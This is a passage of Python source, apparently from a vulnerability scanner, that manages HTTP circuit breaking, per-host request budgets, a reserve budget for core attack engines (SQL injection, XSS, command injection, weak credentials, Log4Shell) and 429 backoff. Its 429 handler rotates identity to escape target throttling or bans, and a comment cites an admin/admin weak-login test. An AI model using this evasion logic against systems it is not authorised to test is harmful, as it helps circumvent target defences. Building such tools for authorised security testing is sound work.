        _v = str(os.environ.get("HTTP_BREAKER_EXEMPT_LOOPBACK", "1") or "1").strip().lower()
    except Exception:  # noqa: BLE001 - 环境读取失败按默认豁免处理
        return True
    return _v not in ("0", "false", "no", "off")


def _breaker_host_key(host: str) -> str:
    """接受 host / host:port / 完整 URL，统一成 hostname 小写键。"""
    h = str(host or "").strip()
    if not h:
        return ""
    if "://" in h:
        return _target_host(h)
    try:
        return _target_host("http://" + h)
    except Exception:  # noqa: BLE001
        return h.split("/")[0].split(":")[0].lower()


def _breaker_entry(host: str) -> Dict[str, Any]:
    """取/建 host 的断路器条目（保留历史 `fails`/`until` 键兼容既有守卫）。"""
    return _TARGET_FAIL.setdefault(host, {
        "fails": 0.0, "until": 0.0, "state": "closed", "cooldown": 0.0,
        "probe_inflight": False, "probe_deadline": 0.0,
        "server_error_streak": 0.0,
    })


def _breaker_effective_state(st: Dict[str, Any], now: float) -> str:
    """有效状态：open 且冷却到期 ⇒ half_open（等待/进行单探测）。"""
    raw = str(st.get("state") or "")
    if not raw:
        # 兼容旧结构（仅 fails/until）：until 未到视为 open，否则 closed。
        return "open" if now < float(st.get("until", 0.0)) else "closed"
    if raw == "open" and now >= float(st.get("until", 0.0)):
        return "half_open"
    return raw


def _breaker_close(st: Dict[str, Any]) -> None:
    """闭合断路器并清空各分型连击（成功/探测成功/5xx 探测成功共用）。"""
    st["fails"] = 0.0
    st["until"] = 0.0
    st["state"] = "closed"
    st["cooldown"] = 0.0
    st["probe_inflight"] = False
    st["probe_deadline"] = 0.0
    st["server_error_streak"] = 0.0


def http_breaker_kind(host: str) -> str:
    """断路器状态：``closed`` | ``open`` | ``half_open``（冷却到期即为 half_open）。"""
    key = _breaker_host_key(host)
    if not key:
        return "closed"
    if _is_loopback_host(key) and _http_breaker_exempt_loopback():
        return "closed"
    st = _TARGET_FAIL.get(key)
    if not st:
        return "closed"
    return _breaker_effective_state(st, time.time())


def http_breaker_tripped(url: str) -> bool:
    """该 host 当前是否应拦截请求。

    open（冷却未到期）⇒ True；half_open ⇒ 仅当单探测正在途且未过探测期限时拦下其它
    并发请求（False 表示本次调用方可以进入，真正的探测槽由 `_http_breaker_claim_probe`
    在 `_http_request` 里原子领取，避免探针判据函数产生副作用）。
    """
    host = _target_host(url)
    if not host:
        return False
    if _is_loopback_host(host) and _http_breaker_exempt_loopback():
        return False
    st = _TARGET_FAIL.get(host)
    if not st:
        return False
    now = time.time()
    state = _breaker_effective_state(st, now)
    if state == "open":
        return True
    if state == "half_open":
        return bool(st.get("probe_inflight")) and now < float(st.get("probe_deadline", 0.0))
    return False


def http_breaker_remaining(url: str) -> float:
    host = _target_host(url)
    if not host:
        return 0.0
    if _is_loopback_host(host) and _http_breaker_exempt_loopback():
        return 0.0
    st = _TARGET_FAIL.get(host) or {}
    now = time.time()
    state = _breaker_effective_state(st, now)
    if state == "open":
        return max(0.0, float(st.get("until", 0.0)) - now)
    if state == "half_open" and st.get("probe_inflight"):
        return max(0.0, float(st.get("probe_deadline", 0.0)) - now)
    return 0.0


def _http_breaker_claim_probe(url: str) -> bool:
    """half_open 时原子领取唯一探测槽（供 `_http_request` 在放行前调用）。

    返回 True 表示**本次请求就是那 1 个探测请求**；False 表示非 half_open 或槽已被占用。
    """
    host = _target_host(url)
    if not host:
        return False
    if _is_loopback_host(host) and _http_breaker_exempt_loopback():
        return False
    st = _TARGET_FAIL.get(host)
    if not st:
        return False
    now = time.time()
    if _breaker_effective_state(st, now) != "half_open":
        return False
    if st.get("probe_inflight") and now < float(st.get("probe_deadline", 0.0)):
        return False
    st["state"] = "half_open"
    st["probe_inflight"] = True
    st["probe_deadline"] = now + _BREAKER_PROBE_TTL_S
    return True


def reset_http_breaker(host: str = "") -> None:
    """重置目标失败熔断器（与 `reset_http_budget` 对称的诊断/测试接口，无行为变更）。

    见 docs/records/incidents/2026-09-30-target-fail-breaker-host-key.md —— `_TARGET_FAIL`
    是**进程级**全局且键**仅 hostname、不含端口** ⇒ 同一主机的不同端口/多轮扫描共享同一个
    熔断状态，而切目标时只有 `get_shared_session` 会顺手清**预算**、熔断器**没有**任何
    重置入口（实测：一个用例发 ~150 个 404 就打到 60s 冷却 ⇒ 后续同主机用例全部被
    `[REQUEST-BREAKER]` 短路、lab 收到 0 请求 ⇒ "单跑过、批量挂"）。
    """
    try:
        if host:
            _TARGET_FAIL.pop(_target_host(host), None)
        else:
            _TARGET_FAIL.clear()
    except Exception:  # noqa: BLE001 - Reset failure never affects caller
        pass


def note_target_fail(url: str, kind: str = "transport") -> None:
    """请求失败分型记账（R17c 断路器状态机）。

    kind=transport（默认，status 0 / DNS / 连接重置）才计入熔断；
    server_error（5xx）连续 10 次 → QPS 减半，不打开断路器；
    rate_limited（429）走既有 note_target_429 退避；
    blocked（403/WAF）交给 WAF 哨兵，不进入熔断。
    默认参数保持 `note_target_fail(url)` 旧调用形态（AST 守卫按 Name 调用识别）。
    """
    host = _target_host(url)
    if not host:
        return
    _kind = str(kind or "transport").strip().lower()
    if _kind not in _BREAKER_KINDS:
        _kind = "transport"
    _loop_exempt = _is_loopback_host(host) and _http_breaker_exempt_loopback()
    if _kind == "rate_limited":
        note_target_429(url)
        return
    if _kind == "blocked":
        return
    if _kind == "server_error":
        # 5xx 说明传输层可达：清零 transport 连击，并让 half_open 探测成功闭合。
        note_transport_observation(url, True)
        if _loop_exempt:
            return
        now = time.time()
        st = _breaker_entry(host)
        state = _breaker_effective_state(st, now)
        if state == "open":
            return
        if state == "half_open":
            _breaker_close(st)
        else:
            st["fails"] = 0.0
        st["server_error_streak"] = float(st.get("server_error_streak", 0.0)) + 1.0
        if st["server_error_streak"] >= _BREAKER_HALVE_AFTER_SERVER_ERRORS:
            st["server_error_streak"] = 0.0
            try:
                _cur = float(getattr(_global_rate_limit, "rate", 0.0) or 0.0)
                if _cur > 0:
                    _new = max(_http_bucket_qps_floor(), round(_cur * 0.5, 3))
                    if _new < _cur:
                        _global_rate_limit.rate = _new
                        logger.warning(
                            f"🐢 [5xx 降速] {host} 连续 5xx 达 {_BREAKER_HALVE_AFTER_SERVER_ERRORS} 次 → "
                            f"QPS {_cur:.2f} → {_new:.2f}（不熔断）")
            except Exception:  # noqa: BLE001 - 降速记账失败不影响主流程
                pass
        return
    # kind == "transport"
    # 2026-10-17 Loopback exemption: Local loopback targets do not participate in failure circuit breaking.
    # Failure leads to 25 consecutive attempts, then all subsequent engine requests are skipped by [REQUEST-BREAKER]
    # Findings dropped from 43 to 4. This is a feedback loop: throttling causes request failure, which triggers circuit breaking
    # Circuit breaking amplifies failure. Local testbed lacks the 'target down' semantics, only creating false negatives for it
    if _loop_exempt:
        # 2026-12-12 R12-③：熔断豁免 ≠ 观测豁免 —— loopback 失联照常登记，
        # 心跳层据此提前告警（容器死亡实证场景）。
        note_transport_observation(url, False)
        return
    now = time.time()
    st = _breaker_entry(host)
    state = _breaker_effective_state(st, now)
    if state == "open":
        return
    if state == "half_open":
        # 探测失败 → 重新 open，冷却翻倍（上限 300s）。
        note_transport_observation(url, False)
        prev = float(st.get("cooldown") or 0.0)
        base = float(settings.http_breaker_cooldown_s or 60)
        new_cd = min(_BREAKER_COOLDOWN_MAX_S, (prev * 2.0) if prev > 0 else (base * 2.0))
        st["cooldown"] = new_cd
        st["until"] = now + new_cd
        st["state"] = "open"
        st["fails"] = 0.0
        st["probe_inflight"] = False
        st["probe_deadline"] = 0.0
        logger.warning(f"🔁 [半开探测失败] {host} → 重新熔断 {new_cd:.0f}s")
        return
    st["fails"] = float(st.get("fails", 0.0)) + 1.0
    note_transport_observation(url, False)
    threshold = float(settings.http_breaker_fail_threshold or 25)
    if st["fails"] >= threshold:
        cooldown = float(settings.http_breaker_cooldown_s or 60)
        st["until"] = now + cooldown
        st["cooldown"] = cooldown
        st["state"] = "open"
        st["fails"] = 0.0
        st["probe_inflight"] = False
        st["probe_deadline"] = 0.0
        logger.warning(
            f"🛑 [失败熔断] {host} 连续失败达 {threshold:.0f} 次 → 冷却 {cooldown:.0f}s，"
            f"期间请求直接跳过（避免空转）")


def note_target_success(url: str) -> None:
    """成功/有响应 ⇒ 闭合断路器并清零该 host 的连续失败计数（熔断自愈）。"""
    host = _target_host(url)
    if host and host in _TARGET_FAIL:
        _breaker_close(_TARGET_FAIL[host])
    note_transport_observation(url, True)


def transport_health_snapshot() -> Dict[str, Dict[str, float]]:
    """传输层失联快照（2026-12-12 R12-③，loopback 也覆盖）。

    返回 {host: {streak, since, last, tier}}；tier: 0=正常, 1=warning
    (streak>=_TRANSPORT_FAIL_WARN), 2=critical(>=_TRANSPORT_FAIL_CRITICAL)。
    永不抛错。与熔断快照（target_health_snapshot）互补，不合并——熔断豁免
    目标在这里仍可见。
    """
    try:
        out: Dict[str, Dict[str, float]] = {}
        for host, st in list(_TRANSPORT_FAILS.items()):
            try:
                _streak = float(st.get("streak", 0.0))
                if _streak <= 0.0:
                    continue
                _tier = 0.0
                if _streak >= float(_TRANSPORT_FAIL_CRITICAL):
                    _tier = 2.0
                elif _streak >= float(_TRANSPORT_FAIL_WARN):
                    _tier = 1.0
                out[host] = {
                    "streak": _streak,
                    "since": float(st.get("since", 0.0)),
                    "last": float(st.get("last", 0.0)),
                    "tier": _tier,
                }
            except Exception:  # noqa: BLE001
                continue
        return out
    except Exception:  # noqa: BLE001 - 快照永不抛错
        return {}


def target_health_snapshot() -> Dict[str, Dict[str, float]]:
    """目标健康快照（2026-12-12 R11，失联主动告警数据源）。

    背景（struts2/solr 复扫实证）：容器死亡时扫描器只会逐请求 15s×4 空等，日志只有零散
    [REQUEST-FAILED]/[失败熔断]，没有一行「目标失联」汇总判据 —— 外部要靠 netstat+docker
    手工破案。本快照把熔断器内部状态暴露为只读视图：fails=连续失败计数、until=熔断
    冷却截止（epoch 秒，0=未熔断）、in_cooldown=是否处于冷却。供心跳消费输出告警。
    """
    try:
        now = time.time()
        out: Dict[str, Dict[str, float]] = {}
        for host, st in list(_TARGET_FAIL.items()):
            try:
                out[host] = {
                    "fails": float(st.get("fails", 0.0)),
                    "until": float(st.get("until", 0.0)),
                    "in_cooldown": 1.0 if now < float(st.get("until", 0.0)) else 0.0,
                }
            except Exception:  # noqa: BLE001 - 单条损坏不影响整表
                continue
        return out
    except Exception:  # noqa: BLE001 - 快照永不抛错
        return {}


# 2026-12-12 R12-③ 目标失联快速检测：传输层逐 host 失败连击登记。
# 背景：`_TARGET_FAIL`（熔断器）对 loopback 豁免（2026-10-17，本机靶场语义），
# 而 12-12 spring/solr 容器死亡事故的目标恰是 127.0.0.1 —— 熔断+心跳冷却告警
# 对这批目标结构性失明，失联要等外部 netstat 手工破案。本登记**与熔断解耦**：
# 只观测不计闸，loopback 也记；心跳消费 warning 档提前到「连击达阈值但未熔断」。
_TRANSPORT_FAILS: Dict[str, Dict[str, float]] = {}
_TRANSPORT_FAILS_MAX = 64
_TRANSPORT_FAIL_WARN = 8
_TRANSPORT_FAIL_CRITICAL = 20


def note_transport_observation(url: str, ok: bool) -> None:
    """传输层观测登记（成功/失败二值，与熔断完全解耦；永不抛错）。

    loopback 目标同样登记 —— 容器死亡对 127.0.0.1 靶场就是真实失联，
    这正是熔断豁免留下的观测盲区。容量 FIFO 限幅防长扫膨胀。
    """
    try:
        host = _target_host(url)
        if not host:
            return
        if ok:
            st = _TRANSPORT_FAILS.get(host)
            if st is not None:
                st["streak"] = 0.0
            return
        now = time.time()
        st = _TRANSPORT_FAILS.get(host)
        if st is None:
            if len(_TRANSPORT_FAILS) >= _TRANSPORT_FAILS_MAX:
                _oldest = next(iter(_TRANSPORT_FAILS))
                _TRANSPORT_FAILS.pop(_oldest, None)
            st = {"streak": 0.0, "since": now}
            _TRANSPORT_FAILS[host] = st
        st["streak"] = float(st.get("streak", 0.0)) + 1.0
        st["last"] = now
        st["since"] = float(st.get("since") or now)
    except Exception:  # noqa: BLE001
        pass


# ------------------------------------------------------------
# ------------------------------------------------------------
_HTTP_REQ_COUNT: Dict[str, int] = {}

# ------------------------------------------------------------
# Core attack engine reserve pool (2026-11-04, A3/Wave2): Core engine is still reserved after regular budget exhaustion
# Incident: Altoro's actual test for weak password true line (/login, admin/admin) was blocked once by 'budget exhaustion'
# Not sent out ⇒ Detection rate is artificially low. Hard boundary: explicit static cap (explicit>0) under reserve **disabled**
# ------------------------------------------------------------
_CORE_ATTACK_ENGINES = frozenset({
    "sqli", "xss", "cmdi", "weak_credential", "idor", "log4shell", "deserialization",
})
_BUDGET_FLOOR_RATIO = 0.12
_HTTP_FLOOR_COUNT: Dict[str, int] = {}

# ------------------------------------------------------------
# Incident: Since the reserve pool was implemented on 2026-11-04, the engine identifier has been required, but _http_request only comes from
# ------------------------------------------------------------
_CURRENT_ENGINE: contextvars.ContextVar[str] = contextvars.ContextVar(
    "vulnclaw_current_engine", default=""
)


def set_current_engine(name: str):
    """绑定当前任务的引擎身份；返回 Token 交给 clear_current_engine 复位。"""
    return _CURRENT_ENGINE.set(str(name or "").strip().lower())


def clear_current_engine(token) -> None:
    """复位引擎身份（必须在 finally 调，否则同 worker 后续任务会串台）。"""
    try:
        _CURRENT_ENGINE.reset(token)
    except Exception:  # # noqa: BLE001 - Cross Task reset failure defaults to empty identity
        _CURRENT_ENGINE.set("")


def current_engine() -> str:
    """当前任务的引擎标识；无绑定时返回空串（= 既有无引擎语义）。"""
    try:
        return str(_CURRENT_ENGINE.get() or "")
    except Exception:  # noqa: BLE001 - context var read must never raise
        return ""


def is_core_attack_engine(name: str) -> bool:
    """核心攻击引擎名单唯一判定入口（大小写不敏感）。"""
    return str(name or "").strip().lower() in _CORE_ATTACK_ENGINES


def reset_http_budget(host: str = "") -> None:
    """重置请求预算计数（切换扫描目标时调用）。host 为空则全清。"""
    if host:
        _HTTP_REQ_COUNT.pop(_target_host(host), None)
        _HTTP_FLOOR_COUNT.pop(_target_host(host), None)
    else:
        _HTTP_REQ_COUNT.clear()
        _HTTP_FLOOR_COUNT.clear()


def _count_http_request(url: str) -> None:
    host = _target_host(url)
    if host:
        _HTTP_REQ_COUNT[host] = _HTTP_REQ_COUNT.get(host, 0) + 1


#
# Incident (R25 actual, report 20261023_013341): The automatic tiering budget 16000 of 127.0.0.1 was burned through at 01:26:59
#
# 'Target/local service does not have semantics of being knocked down or banned'. Request budget gate is a similar protection (prevents overloading a single external asset)
#
# Intentional load testing/evidentiary constraints ⇒ Continue to be effective, retain reproducible capping ability
def _budget_host_exempt(url: str) -> bool:
    """该目标的请求预算闸是否被豁免（本机回环 + 未显式静态封顶）。

    只豁免**自动分档**预算；`http_max_requests_per_target > 0` 的静态硬上限
    （用户显式封顶）继续生效，保留可复现的限流取证能力。
    """
    try:
        if int(settings.http_max_requests_per_target or 0) > 0:
            return False
    except Exception:  # # noqa: BLE001 - Read configuration failure defaults to non-exempt conservative handling
        return False
    try:
        return _is_loopback_host(_target_host(url))
    except Exception:  # noqa: BLE001
        return False


def _budget_floor_applies(url: str) -> bool:
    """保底池是否适用（纯自动分档模式：auto 开且无静态硬上限）。

    显式静态封顶（explicit > 0）下保底禁用：静态值是用户意图的绝对上限，
    保底池绝不突破硬上限。
    """
    try:
        if int(settings.http_max_requests_per_target or 0) > 0:
            return False
        return bool(settings.http_budget_auto_enabled)
    except Exception:  # # noqa: BLE001 - Read configuration failure defaults to reserve inapplicable (conservative)
        return False


def _budget_floor_limit(budget: int) -> int:
    """保底份额大小：档位预算的 12%，至少 1 次请求。"""
    return max(1, int(round(budget * _BUDGET_FLOOR_RATIO)))


def http_budget_exhausted(url: str, engine: str = "") -> bool:
    """该 host 是否已用尽单目标请求预算（0/负 = 不限制）。

    engine 为核心攻击引擎且保底池适用时：常规耗尽后仍放行，直到保底份额
    （_budget_floor_limit）也消耗完毕。其余情形与既有语义完全一致。
    """
    if _budget_host_exempt(url):
        return False
    budget = effective_http_budget(url)
    if budget <= 0:
        return False
    host = _target_host(url)
    if not host:
        return False
    # Layer A: Explicit engine priority, otherwise use the current task's ContextVar identity as a fallback
    # Maintain the semantics of 'single parameter call' unchanged (orchestration layer and existing guards monkeypatch are both single parameter)
    # Otherwise, single parameter will also be backed up to core engine after ctx power supply ⇒ Difference never holds ⇒ Reserve share never deducted
    if engine is None:
        _eff_engine = ""
    else:
        _eff_engine = str(engine or current_engine() or "").strip().lower()
    if _HTTP_REQ_COUNT.get(host, 0) >= budget:
        if (
            _eff_engine in _CORE_ATTACK_ENGINES
            and _budget_floor_applies(url)
            and _HTTP_FLOOR_COUNT.get(host, 0) < _budget_floor_limit(budget)
        ):
            return False
        return True
    return False


# ------------------------------------------------------------
# ------------------------------------------------------------
_TARGET_SCALE: Dict[str, int] = {}
_TIERS_CACHE: Optional[list] = None


def note_target_scale(host_or_url: str, assets: int) -> None:
    """recon/爬虫上报该目标已发现端点数。只增不减（多轮爬取取最大值）。"""
    try:
        host = _target_host(host_or_url) or str(host_or_url).lower()
        if not host:
            return
        n = int(assets or 0)
        if n > int(_TARGET_SCALE.get(host, 0) or 0):
            _TARGET_SCALE[host] = n
    except Exception:  # # noqa: BLE001 - Tier reporting failure never affects main process
        pass


def _parse_budget_tiers() -> list:
    """解析 HTTP_BUDGET_TIERS（JSON 数组，元素 {"max_assets":N,"budget":M}）。

    按 max_assets 升序，max_assets=-1 为"之上全部"兜底档（排最后）。
    配置缺失/格式错 ⇒ 返回空列表 ⇒ 回落静态预算（绝不因配置问题中断扫描）。
    """
    global _TIERS_CACHE
    if _TIERS_CACHE is not None:
        return _TIERS_CACHE
    tiers = []
    try:
        import json as _json
        raw = str(settings.http_budget_tiers or "").strip()
        if raw:
            parsed = _json.loads(raw)
            if isinstance(parsed, list):
                for item in parsed:
                    if not isinstance(item, dict):
                        continue
                    ma = int(item.get("max_assets", 0))
                    bg = int(item.get("budget", 0))
                    if bg > 0:
                        tiers.append((ma, bg))
                tiers.sort(key=lambda x: (x[0] < 0, x[0]))
    except Exception:  # noqa: BLE001
        tiers = []
    _TIERS_CACHE = tiers
    return tiers


_PROFILE_REQUEST_BUDGET: int = 0


def set_profile_request_budget(budget: int) -> None:
    """Publish the scan profile's request budget to the per-host HTTP gate.

    2026-11-16 Q1 fix: effective_http_budget previously capped every auto-tier
    budget at a hard-coded 2000-request floor whenever the user left
    HTTP_MAX_REQUESTS_PER_TARGET unset (0). A standard-profile scan
    (budget_requests=20000) starved at that 2000 floor: the rest run recorded
    budget_exhausted:per_host_http_budget=265 + evidence_starved:budget=238
    (_runtime_cache/tmp/_r2_rest.log:753-759, relay _relay_q1.md). Wiring: the
    orchestrator calls this setter from _apply_scan_profile. 0 means "profile
    without a request budget" and keeps the legacy tier/floor behavior (the safe profile has no budget, so safe behavior is unchanged); an explicit
    HTTP_MAX_REQUESTS_PER_TARGET > 0 still wins as the hard cap (min).
    """
    global _PROFILE_REQUEST_BUDGET
    try:
        _PROFILE_REQUEST_BUDGET = max(0, int(budget or 0))
    except Exception:  # noqa: BLE001 - a bad profile budget must never break the gate
        _PROFILE_REQUEST_BUDGET = 0


def effective_http_budget(url: str) -> int:
    """该 host 生效的请求预算：自动分档优先，否则静态预算。

    兜底链（务必不出错）：任何异常 → 回落 `http_max_requests_per_target`；
    静态值 > 0 时作为**硬上限**（min）防止分档失控。
    """
    try:
        explicit = int(settings.http_max_requests_per_target or 0)
        if not settings.http_budget_auto_enabled:
            return explicit
        tiers = _parse_budget_tiers()
        if not tiers:
            return explicit
        host = _target_host(url)
        assets = int(_TARGET_SCALE.get(host, 0) or 0)
        chosen = tiers[-1][1]
        for ma, bg in tiers:
            if ma < 0 or assets <= ma:
                chosen = bg
                break
        # 2026-11-16 Q1 fix: with no explicit static cap (HTTP_MAX_REQUESTS_PER_
        # TARGET == 0), a scan profile's own request budget (published via
        # set_profile_request_budget; standard=20000) lifts the tier budget instead
        # of the legacy hard-coded 2000 floor that starved standard/deep scans
        # (265 budget_exhausted + 238 evidence_starved, _r2_rest.log:753-759).
        # The explicit > 0 branch below still wins as the hard cap (min); profiles
        # without a budget (safe) keep the pure tier behavior unchanged.
        if _PROFILE_REQUEST_BUDGET > 0:
            chosen = max(chosen, _PROFILE_REQUEST_BUDGET)
        if explicit > 0:
            chosen = min(chosen, explicit)
        return chosen
    except Exception:  # noqa: BLE001
        return int(settings.http_max_requests_per_target or 0)


def http_budget_stats() -> Dict[str, int]:
    """各 host 已发请求数（诊断用）。"""
    return dict(_HTTP_REQ_COUNT)


def target_429_stats() -> Dict[str, float]:
    """429 降速计数器（诊断用）。"""
    return dict(_TARGET_429)


def note_target_ok() -> None:
    """**429 降速后的自动回升（AIMD）**：连续 `target_429_recover_s` 秒无 429 就往上抬。

    为什么需要：降速只减不增 ⇒ 一次瞬时限流会把全局 QPS 永久压在地板（0.5），
    整轮都在爬。现在按 AIMD（加性增、乘性减）慢慢恢复，上限＝初始 RPS。
    调用点在 `_http_request` 的成功路径（status < 400），开销只有一次比较。
    """
    try:
        now = time.time()
        last_429 = float(_TARGET_429.get("last_ts") or 0.0)
        if not last_429:
            return
        recover_s = float(settings.target_429_recover_s or 60)
        if now - last_429 < recover_s:
            return
        if now - float(_TARGET_429.get("last_ok_ts") or 0.0) < 5.0:
            return
        ceiling = float(_TARGET_429.get("ceiling") or 0.0) or float(settings.rps or 3)
        cur = float(getattr(_global_rate_limit, "rate", 0) or 0)
        if cur >= ceiling:
            return
        step = float(settings.target_429_recover_step or 0.25)
        new_qps = min(ceiling, max(cur * (1.0 + step), cur + 0.1))
        _global_rate_limit.rate = new_qps
        _TARGET_429["last_ok_ts"] = now
        logger.info(f"🐇 [429 回升] 已 {now - last_429:.0f}s 无 429 → 全局 QPS {cur:.2f} → {new_qps:.2f}")
        try:
            loop = asyncio.get_running_loop()
        except RuntimeError:
            loop = None
        if loop is not None:
            loop.create_task(_global_rate_limit.set_qps(new_qps))
    except Exception:  # # noqa: BLE001 - Rise logic failure never affects requests
        pass


def note_target_429(url: str = "") -> None:
    """目标返回 429（限流）时**实时降速**：每 5s 最多反应一次，全局 QPS 减半（地板 0.5）。

    同步上下文也能工作：直接改 `_global_rate_limit.rate`（限流器下一轮取令牌即生效），
    并尽力在事件循环里 `set_qps` 让底层限流器同步。任何异常静默（绝不因降速逻辑影响主流程）。
    """
    now = time.time()
    try:
        if now - float(_TARGET_429.get("last_ts") or 0.0) < 5.0:
            return
        _TARGET_429["last_ts"] = now
        _TARGET_429["hits"] = float(_TARGET_429.get("hits") or 0.0) + 1.0
        cur = float(getattr(_global_rate_limit, "rate", 0) or 0)
        if cur <= 0:
            cur = float(settings.rps or 3)
        if not _TARGET_429.get("ceiling"):
            _TARGET_429["ceiling"] = cur
        _floor = float(settings.target_429_qps_floor or 2.0)
        new_qps = max(_floor, cur * 0.7)
        _global_rate_limit.rate = new_qps
        # 2026-09-25: Fingerprint 429 deceleration cannot be solved, but 'change identity' can escape single account throttling/banning
        rotate_shared_identity()
        logger.warning(
            f"🐢 [429 降速] 目标限流（第 {int(_TARGET_429['hits'])} 次）→ "
            f"全局 QPS {cur:.2f} → {new_qps:.2f}（已尝试切换身份；url={str(url)[:70]}）"
        )
        try:
            loop = asyncio.get_running_loop()
        except RuntimeError:
            loop = None
        if loop is not None:
            loop.create_task(_global_rate_limit.set_qps(new_qps))
    except Exception:  # # noqa: BLE001 - Deceleration logic failure never affects requests
        pass


# ============================================================
# ------------------------------------------------------------
# ------------------------------------------------------------
# Add: Only accumulate successful counts for 2xx/3xx (no AIMD boost); accumulate failures and slow down gently for 429/5xx.
def _http_bucket_qps_floor() -> float:
    """HTTP 桶降速地板：操作者配置 RPS 的一半，绝不低于 0.5。"""
    try:
        return max(0.5, round(float(settings.rps or 3.0) * 0.5, 3))
    except Exception:  # noqa: BLE001
        return 0.5


def _http_bucket_feedback(url: str, status, decelerate: bool = True) -> None:
    """按响应状态给 HTTP 桶记账（只计数 + 429/5xx 温和降速）。

    刻意不调用 impl.record_success：AdaptiveRateLimiter.record_success 在成功率 >0.9
    时会把 qps ×1.5 抬升，那是 LLM 桶的 AIMD 语义；HTTP 目标侧共用会在一次顺畅的
    资产普查后把发包速率翻倍，突破操作者配置口径。
    """
    try:
        # AdaptiveRateLimiter is None before the first acquire; the counter must be immediately visible.
        _stats = getattr(_global_rate_limit, "_http_stats", None)
        if not isinstance(_stats, dict):
            return
        try:
            _st = int(status or 0)
        except Exception:  # noqa: BLE001
            _st = 0
        if _st == 429 or _st >= 500:
            _stats["failure"] += 1
            if decelerate:
                _cur = float(getattr(_global_rate_limit, "rate", 0.0) or 0.0)
                if _cur > 0:
                    _new = max(_http_bucket_qps_floor(), round(_cur * 0.7, 3))
                    if _new < _cur:
                        _global_rate_limit.rate = _new
        elif _st > 0:
            _stats["success"] += 1
    except Exception:  # noqa: BLE001 - Accounting failure does not affect the request.
        pass


def http_rate_limit_stats() -> Dict[str, float]:
    """HTTP 限流桶可观测快照（诊断/报告用，只读）。"""
    _stats = dict(getattr(_global_rate_limit, "_http_stats", {}) or {})
    try:
        _rps = float(settings.rps or 0.0)
    except Exception:  # noqa: BLE001
        _rps = 0.0
    return {
        "qps": float(getattr(_global_rate_limit, "rate", 0.0) or 0.0),
        "rps_configured": _rps,
        "qps_floor": _http_bucket_qps_floor(),
        "acquire": float(_stats.get("acquire", 0) or 0),
        "wait_s": float(_stats.get("wait_s", 0.0) or 0.0),
        "success": float(_stats.get("success", 0) or 0),
        "failure": float(_stats.get("failure", 0) or 0),
    }


def http_request_count(host: str) -> int:
    """该 host 累计发出的 HTTP 请求数（诊断用）。"""
    _h = str(host or "").strip()
    if _h and "://" not in _h:
        _h = "http://" + _h
    return int(_HTTP_REQ_COUNT.get(_target_host(_h), 0))


# ============================================================
# ============================================================
def _runtime_cache_dir() -> str:
    root = os.path.dirname(os.path.dirname(os.path.dirname(os.path.dirname(
        os.path.abspath(__file__)))))
    return os.path.join(root, "_runtime_cache")


def iter_report_archives(reports_dir) -> list:
    """列出所有扫描报告归档 zip —— **含滚动归档** `reports_archive.<n>.zip`。

    2026-10-05：归档轮转（`compact_runtime_artifacts` 的 reports 分支 +
    `_roll_if_oversize`）会把冷 `report_*` **全量**收进 zip，滚动后还会出现带编号的
    归档文件。消费方只 glob 活目录会**静默丢掉全部历史报告**——
    实测 `live_report_json = 0` / `archived_report_json = 13`（数据在，只是没人读）。
    """
    try:
        return sorted(p for p in Path(str(reports_dir)).glob("reports_archive*.zip")
                      if p.is_file())
    except OSError:
        return []


def list_archived_report_names(reports_dir) -> list:
    """归档 zip 内的报告条目名（只列名字，不读内容）。"""
    import zipfile as _zip

    names: list = []
    for zp in iter_report_archives(reports_dir):
        try:
            with _zip.ZipFile(zp) as z:
                names.extend(n for n in z.namelist()
                             if n.endswith(".json")
                             and "report_" in os.path.basename(n))
        except Exception as exc:  # noqa: BLE001 - Fault tolerance but not silent: corrupted archiving must be visible.
            logger.warning(f"⚠️ 报告归档不可读 {zp.name}: {type(exc).__name__}: {exc}")
    return names


def read_archived_report_text(reports_dir, name: str) -> Optional[str]:
    """按条目名从任意归档 zip 读报告原文；读不到返回 `None`。

    只接受**裸条目名**（与 `os.path.basename` 相同），不接受路径片段 —— 否则这个
    函数会退化成"任意读取 zip 内成员"的口子（同 `validate_safe_filename_fragment`
    的思路）。读失败会告警，不静默返回 None。
    """
    import zipfile as _zip

    base = os.path.basename(str(name))
    if not base or base != str(name):
        return None
    for zp in iter_report_archives(reports_dir):
        try:
            with _zip.ZipFile(zp) as z:
                if name in z.namelist():
                    return z.read(name).decode("utf-8", "replace")
        except Exception as exc:  # noqa: BLE001 - As above: alert instead of silent
            logger.warning(f"⚠️ 报告归档读取失败 {zp.name}: {type(exc).__name__}: {exc}")
    return None


def compact_runtime_artifacts(junk_max_age_h: float = 2.0,
                             keep_persistence: int = 3,
                             keep_cookies: int = 4,
                             live_grace_s: float = 3600.0,
                             dry_run: bool = False) -> Dict[str, int]:
    """把 `_runtime_cache` 的过程文件**无损合并成少量归档**（每次扫描启动时调用）。

    2026-09-21 第三版（用户口径："**我要完整的过程，只是把这些文件合并就行了**"）。
      ⇒ 语义从"按数量删除"改为"**多文件 → 单归档**"，**不丢任何过程内容**。

    合并表（冷文件；源文件并入归档成功后即删源，幂等）：
      | 来源                              | 归档                       | 形式            |
      |-----------------------------------|----------------------------|-----------------|
      | `logs/scan_*`                     | `logs/all.log`             | 文本顺序追加（0 字节壳直接删） |
      | `metrics/metrics_*.json`          | `metrics/all.jsonl`        | 每文件一行 JSON  |
      | `http_archive/*.jsonl`            | `http_archive/all.jsonl`   | 原生行追加       |
      | `agent_decisions/*.jsonl`         | `agent_decisions/archive.zip` | zip          |
      | `dag_dead_letter/*.jsonl`         | `dag_dead_letter/archive.zip` | zip          |
      | `baseline/*.json`、`ir/*.json`    | 各自 `archive.zip`          | zip             |
      | `persistence/*`（冷）             | `persistence/archive.zip`  | zip（保 3 个热） |
      | `cookies/*.json`（冷）            | **（不归档）**             | 仅数量上限：保 4 个热，多余删最旧 |
      | `reports/poc/*`（冷）             | `reports/poc_archive.zip`  | zip             |
      | `reports/report_*`（冷轮次）      | `reports/reports_archive.zip` | zip          |
      | 根目录杂项 + `*.tmp/.bak/.old`    | `_runtime_cache/misc_archive.zip` | zip      |

    为什么"能读回"的目录用 zip 而不是拼接：`dag_dead_letter/<scan_id>.jsonl`、
    `baseline/<slug>.json`、`persistence/*.db` 等会被代码按**文件名**读回，
    拼接会破坏按名读取；zip 保持"一个文件一份原始内容"，需要时解开即用。

    `cookies/*.json` 是**唯一的例外**：它是认证素材，归档包不是读取路径，把 cookie jar
    zip 起来再删源，下一轮只能对着壳扫描（历史上已退化过一次，见
    `docs/records/incidents/2026-09-22-auth-material-archived.md`），所以这里只做数量上限。
